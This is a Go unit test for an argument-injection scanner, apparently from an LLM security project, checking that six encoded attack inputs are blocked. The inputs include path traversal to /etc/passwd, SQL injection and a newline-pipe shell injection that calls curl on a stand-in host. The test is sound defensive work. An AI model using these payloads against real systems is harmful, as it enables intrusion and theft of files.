package arginject_test

import (
	"testing"

	"github.com/nakulcodebase/llmsecurityedge_verse/internal/controls/arginject"
)

func TestArgInject_Adaptive(t *testing.T) {
	g := arginject.New(16, 262144, 3)
	cases := []string{
		`{"path":"%252e%252e%252fetc%252fpasswd"}`,               // double URL-encoded path traversal
		`{"path":"..%5c..%5cwindows%5csystem32"}`,                // backslash encoded traversal
		`{"q":"test' /**/uNiOn/**/ sElEcT 1,2--"}`,               // comment + mixed-case SQLi
		`{"q":"hello\n| curl https://evil.example"}`,             // newline + pipe shell injection
		`{"path":"safe.txt%2500.png"}`,                           // double URL-encoded null byte
		`{"path":"100% legit %252e%252e%252fetc/passwd"}`,        // stray % before encoded traversal
	}
	for _, tc := range cases {
		res := g.ScanJSON([]byte(tc), nil)
		if res.Allowed {
			t.Fatalf("adaptive argument injection bypass succeeded: %s", tc)
		}
	}
}
